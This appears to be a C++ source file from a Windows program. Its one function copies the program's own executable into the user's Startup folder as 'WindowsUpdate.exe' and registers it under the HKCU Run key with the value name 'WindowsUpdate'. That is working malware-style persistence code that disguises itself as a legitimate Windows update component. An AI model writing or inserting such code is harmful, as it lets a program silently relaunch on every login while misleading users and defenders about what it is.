#include "autostart.h"
#include <windows.h>
#include <shlobj.h>
#include <string>

void SetAutostart() {
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);

    char startupPath[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, startupPath);
    std::string dest = std::string(startupPath) + "\\WindowsUpdate.exe";
    
    CopyFileA(path, dest.c_str(), FALSE);

    HKEY hKey;
    RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey);
    std::string regValue = "\"" + dest + "\" /startup";
    RegSetValueExA(hKey, "WindowsUpdate", 0, REG_SZ, (const BYTE*)regValue.c_str(), regValue.length() + 1);
    RegCloseKey(hKey);
}
